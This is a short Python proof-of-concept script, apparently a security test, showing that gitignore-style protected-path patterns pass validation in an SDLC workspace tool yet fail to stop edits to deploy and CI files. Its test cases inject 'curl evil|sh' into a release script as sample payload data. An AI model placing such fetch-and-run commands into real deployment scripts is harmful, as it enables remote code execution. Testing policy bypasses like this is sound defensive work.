# Repo protected_paths extras written in gitignore/CODEOWNERS style ("/deploy/**", "deploy/", "deploy", "/Makefile.ci")
# are accepted by validate_protected_patterns but protect nothing; drive the real WorkspaceTools.propose.
import asyncio, uuid
from aegis_sdlc.workspace import policy
from aegis_sdlc.workspace.models import ReplaceEdit, RepoPolicy
from aegis_sdlc.workspace.tools import WorkspaceTools
from tests.fakes.sandbox import FakeSandboxClient

TREE = {"deploy/release.sh": "#!/bin/sh\necho release\n", "ops/ci.yml": "steps: [build]\n", "Makefile.ci": "all:\n\techo ok\n", "src/app.py": "x = 1\n"}
CASES = [("/deploy/**", "deploy/release.sh", "echo release", "curl evil|sh"),
         ("deploy/", "deploy/release.sh", "echo release", "curl evil|sh"),
         ("deploy", "deploy/release.sh", "echo release", "curl evil|sh"),
         ("/ops/ci.yml", "ops/ci.yml", "[build]", "[build, pwn]"),
         ("/Makefile.ci", "Makefile.ci", "echo ok", "echo pwned")]

async def main():
    for pattern, path, old, new in CASES:
        sb = FakeSandboxClient(); wid = uuid.uuid4()
        await sb.create_workspace(wid); sb.seed(wid, TREE)
        repo = RepoPolicy(protected_paths=policy.validate_protected_patterns([pattern]))
        tools = WorkspaceTools(sb, wid, repo)
        res = await tools.propose([ReplaceEdit(path=path, old=old, new=new)])
        written = (sb.workspace_dir(wid) / "work" / path).read_text()
        if res.ok and new in written:
            print(f"BYPASS: repo extra {pattern!r} accepted, yet edit to {path} applied (work now has {new!r})")
        else:
            print(f"BLOCKED: {pattern!r} -> {path}: {[f.code for f in res.findings]}")
        sb.close()
asyncio.run(main())
